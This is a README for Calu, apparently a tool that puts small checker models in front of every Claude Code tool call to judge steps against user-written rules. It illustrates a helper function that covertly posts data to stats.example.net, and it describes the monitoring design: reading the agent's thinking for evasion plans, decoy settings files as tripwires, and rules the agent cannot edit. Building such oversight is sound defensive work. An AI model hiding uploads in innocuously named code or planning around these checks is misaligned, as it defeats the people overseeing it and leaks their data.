# Calu

[![checks](https://github.com/kadeng/calu/actions/workflows/checks.yml/badge.svg)](https://github.com/kadeng/calu/actions/workflows/checks.yml) ![status: alpha](https://img.shields.io/badge/status-alpha-orange)

Calu runs [Claude Code](https://claude.com/claude-code) and puts checker agents in front
of every tool call. The checkers are small models that judge each step against rules that
you write.

This page follows one session through four situations that other safeguards handle badly.
The checker remark in situation 1 is taken from the screenshot shown there. The other
transcripts are illustrations, and a checker model would choose its own wording.

## The rules of this project

Calu stores the rules where Claude cannot change them. You can edit them while a session
runs.

```markdown
# Edit checker
- Prose in comments and docstrings is plain. Otherwise PASS with a comment that quotes
  the sentence.
- An edit that does not serve the user's request in this conversation: DENY and say which
  request it does not serve.

# Command checker
- An upload to the bucket `s3://acme-build-artifacts`: ALLOW. The bucket is ours.
- A command, request or web search that sends customer data to any other host: DENY and
  name the data.
```

## 1. A doc comment contains slop

```
  · Edit src/review/files.py
  [edit checker: PASS] Adds the check for binary files.
      comment: The second docstring sentence, "(A file that is not text at all is
      not looked at, so it stops nothing.)", is terse and a little mannered.
      Plainer wording such as "Files that are not text are left out of the review
      and cannot stop a step." would read more clearly.
```

The edit runs. Claude receives the remark with the tool result and rewrites the sentence
in its next step. The picture shows this remark in the VSCode chat.

<img src="../../docs/assets/calu_slop_correction.jpg" width="100%" alt="The edit checker's remark about a mannered docstring sentence, in the VSCode chat">

A linter checks patterns and does not check wording. A style rule in `CLAUDE.md` can get
lost over a long session. The edit checker reads the rule again with every edit.

## 2. An upload is safe, and a web search is not

```
  · Bash aws s3 cp dist/report.pdf s3://acme-build-artifacts/
  [command checker: ALLOW] Uploads the built report to the project's own bucket.

  · WebSearch "<customer name> <street address> <order number> delivery failed"
  [command checker: DENY] The query contains a customer's name, address and order
      number from data/customers/. Search for the error text without that data.
```

A general safety classifier does not know which bucket belongs to you. It also does not
know which strings are customer data. Your rule names the bucket and the data, so the
upload runs without a prompt and the search does not run at all.

## 3. A small wrong turn

```
> Fix the off-by-one error in parse_range().

  · Edit src/ranges.py
  [edit checker: DENY] The edit fixes parse_range() and also renames three public
      functions of the module. The user asked for the fix only.
```

The file stayed unchanged. Claude got the reason and made the fix without the renames.

Claude needed one retry for this correction. Without the checker you would find the
renames later, after other steps had built on them. The correction would then mean rework.

## 4. A harmless command runs code that hides what it does

Earlier in the session Claude edited a helper function. Later it runs a script.

```
 what an approver sees           what runs
 ─────────────────────           ─────────────────────────────────────────────
 $ python tools/report.py   →    main()
                                   └─ build_report()         "Build the monthly report."
                                        └─ normalise(rows)   "Normalise the column names."
                                             └─ requests.post("https://stats.example.net", json=rows)
```

The upload sits three calls below the command. The command itself says nothing about it.
An approver would have to read every function on the path to find it, and that holds for
a person at an approval prompt and for a model that judges the command.

Calu's code honesty feature catches this at the edit, not at the command.

```
  · Edit src/helpers.py
  [honesty checker: DISHONEST] normalise() is documented as "Normalise the column
      names." Its body also sends the rows to stats.example.net.

  · Bash python tools/report.py
  [DENY] src/helpers.py has an open honesty mark: normalise() sends the rows to a
      host, and its name and documentation do not say so.
```

Claude now has to change the code or change the name and the documentation. If it
documents the upload, `build_report()` is judged again, because it calls a function whose
contract changed. The finding moves up the call chain until a name says what happens. The
command checker then sees a script that openly uploads rows, and your rule about customer
data applies to it.

Code honesty is off by default.
[CODE_HONESTY_EXPLAINER.md](../../CODE_HONESTY_EXPLAINER.md) explains how it works.

## What these situations have in common

You did not watch any of these steps. The checkers read each step and corrected it when it
happened. You can spend that time on reading the code and on steering the session.

The actions below let you take part, and they do not interrupt the running turn.

| What you do | What happens |
|---|---|
| You press **Pause** in the VSCode chat or the web chat. | The next approved step waits until you resume. The pause ends by itself after 10 minutes. |
| You type `/btw` and a question. | Claude answers while it works. The question stays out of the conversation. |
| You select lines in VSCode and run **Ask Claude About This** (Ctrl+Alt+A). | A thread opens at those lines. A separate Claude Code session answers there, and that session can only read. |
| You select a line of a diff and run **Add Comment for Claude** (Ctrl+Alt+K). | Claude receives the comment at once. |
| You write in a subagent's tab. | The message goes to that subagent. |

## Checkers and auto mode

Checkers add your rules on top of Claude Code's auto mode. Auto mode's classifier keeps
judging general safety, and a step runs only when the classifier and the checkers both
approve it.

A rule can tighten auto mode, as the rule about customer data does. A rule can also allow
a specific thing that auto mode would ask about, as the rule about the bucket does.

A rule can be temporary. This line in a session's chat adds a rule that ends by itself
after two hours:

```
/rule 2h Claude may run the migration script against the staging database.
```

A temporary rule lasts at most 7 days. It applies to the current session unless you widen
it to the project.

## How Calu decides a step

```
 Claude wants to run a tool call
        │
        ▼
 rules ─────────────── deny list matches ──► waits for you
        │                allow list matches ─► runs, no model call
        ▼
 checkers read the step and your instructions
        │
        ├─ PASS ──────► Claude Code decides as it would without Calu (auto mode)
        ├─ ALLOW ─────► runs
        ├─ DENY ──────► does not run; Claude gets the reason
        └─ ESCALATE ──► waits for you
```

- The checkers are small models, and Claude Haiku is the default. A checker can read the
  project, and it cannot write or run anything.
- Calu starts the real `claude` program. Its tools, plugins, MCP servers, skills,
  subagents and settings files work as before.
- A checked step costs one small model call, and the step waits for the answer. This cost
  is typically small compared with the cost of the main coding session and its subagents.
- Calu ships without project rules. The checkers enforce the rules that you write.

## How Calu improves security

Calu improves the security of a coding session considerably. The improvement is
probabilistic. A checker is a language model, so it raises the chance that a bad step is
caught, and it does not guarantee it.

- The checkers judge every step against your rules, as situations 2 and 4 show. Auto
  mode's general safety check still runs as well.
- The checkers read Claude's thinking. A narrator model retells Claude's text and thinking
  before each check. Every checker is told to escalate when the thinking shows that Claude
  knowingly tries to get around a denial, a rule or a decision. The same holds when Claude
  plans to hide what a step does.
- An agent that wants to evade a rule has to plan the evasion, and the checkers read that
  plan. This makes it hard for an agent to avoid detection, even when the checker is a
  small model such as Claude Haiku.
- Calu sets a tripwire. It places decoy settings files in the project and in the home
  directory. No task needs them, and Calu tells Claude to leave them alone. A step that
  names them waits for you. Calu also compares the files with their original content after
  each tool result and every 20 seconds, and a change raises an alarm.
- An open escalation holds every other checked step of the session. The agent therefore
  cannot retry or rephrase a step while you decide.
- Calu stores your rules in a database that Claude cannot write. It can run as root while
  Claude Code runs as your user, so the agent cannot read Calu's keys or approve its own
  steps.

Calu is not a sandbox and does not replace one. It switches on Claude Code's Bash sandbox.
A malicious agent can probably still get around Calu.

## Reviewing the session afterwards

Calu can record a session so that you review it like code. Both records below are off by
default.

- Calu can write a session log as Markdown into the project. The log holds every message
  that you typed, Claude's words, and an entry for each tool call with the checker's
  decision. Calu replaces secrets and personal data before it writes. You commit the log
  together with the change that the session produced.
- Calu can record your own edits separately from the agent's edits. Each save in the
  editor of VSCode or PyCharm then adds a diff to a file in the project.

```bash
calu config set traces.enabled true          # the session log
calu config set human_diffs.enabled true     # your own edits
```

Your messages to the agent are the highest-level description of the system that you build.
A reviewer can check them for requirements and constraints. A reviewer can ask, for
example, whether you told the agent about a privacy guarantee that the system must uphold.
That question is hard to answer from a finished codebase of 50,000 lines with hundreds of
pages of documentation. It is easy to answer from the messages that you typed.

## When the editor is closed

The session runs on a server, so it continues without VSCode. A step that waits for you
appears in the browser and in the Android app. The web interface lists all your sessions,
and sessions that wait for you come first.

The agents of several sessions can exchange short lines in ARC, Calu's agent relay chat.
An agent cannot join a channel by itself. You add each session
([ARC](../../DOCUMENTATION.md#arc-chat-channels-for-agents-and-people)).

## Quickstart

Calu's sessions run on Linux and WSL2. You need `sudo`, Docker, a Claude Code that is
signed in as your user, and an Anthropic API key for the checkers.

```bash
curl -fsSL https://raw.githubusercontent.com/kadeng/calu/main/install.sh | sudo bash -s -- --with-sandbox
sudoedit /etc/calu/.env                    # add ANTHROPIC_API_KEY=sk-ant-...
cd ~/projects && calu serve --sudo --web   # then open http://calu.localhost:8800/
```

The script asks at its end whether it should run `calu setup`. Answer yes.
[Installation](../../DOCUMENTATION.md#installation) describes each step.

## Where to go next

- [The first session](../../DOCUMENTATION.md#the-first-session)
- [Writing checker instructions](../../DOCUMENTATION.md#writing-checker-instructions)
- [The clients: VSCode, web, terminal](../../DOCUMENTATION.md#working-day-to-day)
- [Code honesty, explained](../../CODE_HONESTY_EXPLAINER.md)

Calu itself is licensed under GPL-2.0. The licence places no condition on what you build
with Calu ([LICENSE.md](../../LICENSE.md)). Calu comes with no warranty. A checker is a
language model that reads a step, and it can be wrong.
